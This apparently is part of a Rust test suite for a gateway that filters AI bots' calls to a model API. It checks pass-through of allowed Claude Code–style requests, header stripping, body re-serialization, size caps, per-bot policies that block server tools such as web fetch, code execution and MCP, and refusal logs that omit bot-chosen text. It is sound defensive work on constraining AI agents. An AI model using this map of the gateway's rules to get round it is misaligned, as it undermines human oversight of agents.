        "messages": [
            {"role": "user", "content": [{"type": "text", "text": "say hi"}]},
            {
                "role": "system",
                "content": [{"type": "text", "text": "reminder", "cache_control": {"type": "ephemeral"}}],
                "output_config": {"effort": "high"},
            },
        ],
        "system": [
            {"type": "text", "text": "billing header"},
            {"type": "text", "text": "system prompt", "cache_control": {"type": "ephemeral"}},
        ],
        "tools": [tool("Bash", false), tool("Read", false), tool("ToolSearch", false), tool("Monitor", true)],
        "metadata": {"user_id": "u"},
        "max_tokens": 32000,
        "thinking": {"type": "adaptive", "display": "summarized"},
        "context_management": {"edits": [{"type": "clear_thinking_20251015", "keep": "all"}]},
        "output_config": {"effort": "high"},
        "stream": true,
    })
}

/// A later turn, by hand from the reference, with every block the default rule allows: what
/// a provider sends back after the model thought, called its tools, and got their results.
fn claude_code_later_call() -> Value {
    let mut body = claude_code_first_call();
    let png = "iVBORw0KGgo=";
    body["messages"] = json!([
        {"role": "user", "content": "read the file"},
        {"role": "assistant", "content": [
            {"type": "thinking", "thinking": "t", "signature": "s"},
            {"type": "redacted_thinking", "data": "d"},
            {"type": "text", "text": "reading", "citations": [
                {"type": "char_location", "cited_text": "c", "document_index": 0, "document_title": null, "start_char_index": 0, "end_char_index": 1},
            ]},
            {"type": "tool_use", "id": "toolu_1", "name": "Read", "input": {"x": "f"}, "caller": {"type": "direct"}},
            {"type": "tool_use", "id": "toolu_2", "name": "ToolSearch", "input": {"x": "monitor"}},
        ]},
        {"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": "toolu_1", "content": [
                {"type": "text", "text": "contents"},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": png}},
                {"type": "document", "source": {"type": "base64", "media_type": "application/pdf", "data": "JVBERg=="}},
                {"type": "search_result", "source": "local", "title": "t", "content": [{"type": "text", "text": "r"}]},
            ]},
            {"type": "tool_result", "tool_use_id": "toolu_2", "content": [{"type": "tool_reference", "tool_name": "Monitor"}]},
            {"type": "document", "source": {"type": "text", "media_type": "text/plain", "data": "notes"}, "title": "n", "citations": {"enabled": true}},
            {"type": "document", "source": {"type": "content", "content": [
                {"type": "text", "text": "page"},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": png}},
            ]}},
            {"type": "tool_addition", "tool": {"type": "tool_definition", "definition": {"name": "Late", "input_schema": {"type": "object"}}}},
            {"type": "tool_removal", "tool": {"type": "tool_reference", "name": "Bash"}},
            {"type": "text", "text": "go on", "cache_control": {"type": "ephemeral", "ttl": "1h"}},
        ]},
    ]);
    body["tools"]
        .as_array_mut()
        .expect("tools")
        .extend([
            json!({"type": "bash_20250124", "name": "bash"}),
            json!({"type": "text_editor_20250728", "name": "str_replace_based_edit_tool", "max_characters": 1000}),
            json!({"type": "computer_20251124", "name": "computer", "display_width_px": 1, "display_height_px": 1, "allowed_callers": ["direct"]}),
            json!({"type": "memory_20250818", "name": "memory"}),
        ]);
    body["tool_choice"] = json!({"type": "tool", "name": "Late"});
    body
}

fn claude_code_request(
    target: &str,
    body: &Value,
) -> http::Request<http_body_util::Full<bytes::Bytes>> {
    let mut request = http::Request::post(target).header("host", "localhost");
    for (name, value) in [
        ("accept", "application/json"),
        ("accept-encoding", "gzip, deflate, br, zstd"),
        ("anthropic-beta", CLAUDE_CODE_BETAS),
        ("anthropic-dangerous-direct-browser-access", "true"),
        ("anthropic-version", "2023-06-01"),
        ("content-type", "application/json"),
        ("user-agent", "claude-cli/2.1.347 (external, cli)"),
        ("x-api-key", "bot-own-key"),
        ("x-app", "cli"),
        ("x-claude-code-session-id", "s"),
        ("x-stainless-arch", "x64"),
        ("x-stainless-lang", "js"),
        ("x-stainless-os", "Linux"),
        ("x-stainless-package-version", "0.0.0"),
        ("x-stainless-retry-count", "0"),
        ("x-stainless-runtime", "node"),
        ("x-stainless-runtime-version", "v24.0.0"),
        ("x-stainless-timeout", "600"),
    ] {
        request = request.header(name, value);
    }
    request
        .body(http_body_util::Full::new(bytes::Bytes::from(
            body.to_string(),
        )))
        .expect("request")
}

#[tokio::test]
async fn a_claude_code_call_goes_through_as_sent() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    let calls = [
        ("/v1/messages?beta=true", claude_code_first_call()),
        ("/v1/messages?beta=true", claude_code_later_call()),
        (
            "/v1/messages/count_tokens?beta=true",
            claude_code_later_call(),
        ),
    ];
    for (target, body) in &calls {
        let (status, _) = text(send(exit.socket(), claude_code_request(target, body)).await).await;
        assert_eq!(
            status,
            http::StatusCode::OK,
            "{target}: {:?}",
            exit.decisions().last()
        );
    }
    let seen = upstream.seen();
    assert_eq!(seen.len(), calls.len());
    for (seen, (_, body)) in seen.iter().zip(&calls) {
        // serde_json writes compact JSON in key order, as the SDK does, so the bytes are the
        // bot's own.
        assert_eq!(seen.body, body.to_string().into_bytes());
        assert_eq!(shown(&seen.headers, "anthropic-beta"), [CLAUDE_CODE_BETAS]);
        assert_eq!(shown(&seen.headers, "content-type"), ["application/json"]);
        for gone in [
            "anthropic-dangerous-direct-browser-access",
            "x-claude-code-session-id",
            "x-stainless-os",
        ] {
            assert!(!seen.headers.contains_key(gone), "{gone}");
        }
    }
    assert!(exit.decisions().iter().all(|d| d.refusal.is_none()));
}

#[tokio::test]
async fn the_body_sent_is_the_body_judged() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    // Spaces, escapes and a number in exponent form: the upstream gets the compact JSON of the
    // tree the exit judged, not the bot's bytes, and a content type the exit chose.
    let mut sent = br#" { "model" : "m\u0031" , "max_tokens" : 1e3 ,
        "messages" : [ { "role" : "user" , "content" : "caf\u00e9 \ud83d\ude00 \/" } ] } "#
        .to_vec();
    sent.push(b'\n');
    let request = http::Request::post("/v1/messages")
        .header("host", "localhost")
        .header("content-type", "text/plain")
        .body(http_body_util::Full::new(bytes::Bytes::from(sent)))
        .expect("request");
    let (status, _) = text(send(exit.socket(), request).await).await;
    assert_eq!(status, http::StatusCode::OK);
    let seen = upstream.seen();
    assert_eq!(
        String::from_utf8_lossy(&seen[0].body),
        r#"{"model":"m1","max_tokens":1000.0,"messages":[{"role":"user","content":"café 😀 /"}]}"#
    );
    assert_eq!(
        shown(&seen[0].headers, "content-type"),
        ["application/json"]
    );
}

#[tokio::test]
async fn a_body_that_would_grow_past_the_cap_gets_413() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    // Numbers four bytes long that are eighteen once written anew, and a model name that fills
    // the body to just under the cap.
    let numbers = vec!["1e15"; 260_000].join(",");
    let open = r#"{"stop_sequences":["#;
    let middle = r#"],"model":""#;
    let close = r#""}"#;
    let fill = node::MAX_MODEL_BODY - open.len() - numbers.len() - middle.len() - close.len() - 1;
    let body = format!("{open}{numbers}{middle}{}{close}", "m".repeat(fill));
    assert!(body.len() < node::MAX_MODEL_BODY);
    let (status, answer) = text(send(exit.socket(), post("/v1/messages", body)).await).await;
    assert_eq!(status, http::StatusCode::PAYLOAD_TOO_LARGE);
    assert!(answer.is_empty());
    assert!(upstream.seen().is_empty());

    // The same numbers in a small body grow too, and go upstream written anew.
    let small = r#"{"stop_sequences":[1e15],"model":"m"}"#;
    let (status, _) = text(send(exit.socket(), post("/v1/messages", small)).await).await;
    assert_eq!(status, http::StatusCode::OK);
    assert_eq!(
        upstream.seen()[0].body,
        br#"{"stop_sequences":[1000000000000000.0],"model":"m"}"#.as_slice()
    );
}

#[tokio::test]
async fn the_upstream_gets_the_judged_query_and_nothing_else_of_the_target() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    for target in [
        "/v1/messages",
        "/v1/messages?beta=true",
        "/v1/messages/count_tokens",
        "/v1/messages/count_tokens?beta=true",
    ] {
        let (status, _) = text(send(exit.socket(), post(target, plain().to_string())).await).await;
        assert_eq!(status, http::StatusCode::OK, "{target}");
    }
    let targets: Vec<String> = upstream.seen().into_iter().map(|s| s.target).collect();
    assert_eq!(
        targets,
        [
            "/v1/messages",
            "/v1/messages?beta=true",
            "/v1/messages/count_tokens",
            "/v1/messages/count_tokens?beta=true",
        ]
    );
}

#[tokio::test]
async fn a_policy_opens_the_server_tools_it_names_and_nothing_else() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let policy = node::ModelPolicy {
        server_tools: [ServerTool::WebSearch].into(),
    };
    let exit = lab.exit_with_policy("bot-a", &upstream.origin, &tools, policy);

    let search = with(
        "messages",
        json!([
            {"role": "user", "content": "search"},
            {"role": "assistant", "content": [
                {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_search", "input": {"query": "q"}},
                {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content": [
                    {"type": "web_search_result", "url": "https://example.com", "title": "t", "encrypted_content": "e"},
                ]},
            ]},
        ]),
    );
    let mut search = search;
    search["tools"] = json!([{"type": "web_search_20260318", "name": "web_search", "max_uses": 1}]);
    search["tool_choice"] = json!({"type": "tool", "name": "web_search"});
    let opened = Shape::json("web search, opened", search).header(
        "anthropic-beta",
        "web-search-2025-03-05,interleaved-thinking-2025-05-14",
    );
    let answer = raw(exit.socket(), &opened.wire("/v1/messages")).await;
    assert_eq!(
        status_of(&answer),
        200,
        "{answer} {:?}",
        exit.decisions().last()
    );
    assert_eq!(upstream.seen().len(), 1);

    // Everything else stays shut.
    let still_shut = [
        (
            tool(json!({"type": "web_fetch_20260318", "name": "web_fetch"})),
            Refusal::ServerTool(ServerTool::WebFetch),
        ),
        (
            tool(json!({"type": "code_execution_20260521", "name": "code_execution"})),
            Refusal::ServerTool(ServerTool::CodeExecution),
        ),
        (
            with("mcp_servers", json!([])),
            Refusal::Field {
                place: "body",
                name: "mcp_servers",
            },
        ),
        (
            tool(json!({"type": "mcp_toolset", "mcp_server_name": "x"})),
            Refusal::Type {
                place: "tools",
                name: "mcp_toolset",
            },
        ),
        (
            message(json!([url_image()])),
            Refusal::Type {
                place: "image.source",
                name: "url",
            },
        ),
        (
            with("container", json!("c")),
            Refusal::Field {
                place: "body",
                name: "container",
            },
        ),
    ];
    for (body, reason) in still_shut {
        let answer = raw(
            exit.socket(),
            &Shape::json("shut", body).wire("/v1/messages"),
        )
        .await;
        assert_eq!(status_of(&answer), 403, "{answer}");
        assert_eq!(
            exit.decisions().last().and_then(|d| d.refusal),
            Some(reason)
        );
    }
    let beta =
        Shape::json("fetch beta", plain()).header("anthropic-beta", "code-execution-2025-05-22");
    assert_eq!(
        status_of(&raw(exit.socket(), &beta.wire("/v1/messages")).await),
        403
    );
    assert_eq!(upstream.seen().len(), 1);

    // Another bot's exit keeps the default.
    let other = lab.exit("bot-b", &upstream.origin, &tools);
    let answer = raw(other.socket(), &opened.wire("/v1/messages")).await;
    assert_eq!(status_of(&answer), 403);
    assert_eq!(upstream.seen().len(), 1);
}

#[tokio::test]
async fn a_refusal_logs_no_name_the_bot_chose() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    let marker = "bot-chosen-marker";
    let shapes = [
        Shape::json("field", with(marker, json!(1))),
        Shape::json("tool type", tool(json!({"type": marker, "name": "x"}))),
        Shape::json("block type", message(json!([{"type": marker}]))),
        Shape::json(
            "source type",
            message(json!([{"type": "image", "source": {"type": marker}}])),
        ),
        Shape::json(
            "server tool use",
            message(json!([{"type": "server_tool_use", "name": marker}])),
        ),
        Shape::json(
            "role",
            with("messages", json!([{"role": marker, "content": "x"}])),
        ),
        Shape::json("beta", plain()).header("anthropic-beta", marker),
        Shape::json("version", plain()).header("anthropic-version", marker),
        Shape::bytes("not json", marker.as_bytes().to_vec()),
    ];
    for shape in &shapes {
        assert_eq!(
            status_of(&raw(exit.socket(), &shape.wire("/v1/messages")).await),
            403,
            "{}",
            shape.what
        );
    }
    let decisions = exit.decisions();
    assert_eq!(decisions.len(), shapes.len());
    assert!(
        decisions.iter().all(|d| d.refusal.is_some()),
        "{decisions:?}"
    );
    let shown = format!("{decisions:?} {decisions:#?}");
    assert!(!shown.contains(marker), "{shown}");
    assert!(upstream.seen().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "a measurement, not a check: cargo test --release -p node --test model_body whole_call_at_the_cap -- --ignored --nocapture"]
async fn whole_call_at_the_cap() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    let head = r#"{"model":"m","max_tokens":1,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"base64","media_type":"image/png","data":""#;
    let close = r#""}}]}]}"#;
    let mut body = head.as_bytes().to_vec();
    body.extend(std::iter::repeat_n(
        b'A',
        node::MAX_MODEL_BODY - head.len() - close.len(),
    ));
    body.extend_from_slice(close.as_bytes());
    let body = bytes::Bytes::from(body);
    let mut runs = Vec::new();
    for _ in 0..7 {
        let start = std::time::Instant::now();
        let (status, _) = text(send(exit.socket(), post("/v1/messages", body.clone())).await).await;
        runs.push(start.elapsed());
        assert_eq!(status, http::StatusCode::OK);
    }
    assert!(upstream.seen().iter().all(|seen| seen.body == body));
    runs.sort();
    eprintln!(
        "whole call, {} bytes: median {:?}, range {:?} to {:?}, 7 runs",
        body.len(),
        runs[3],
        runs[0],
        runs[6]
    );
}
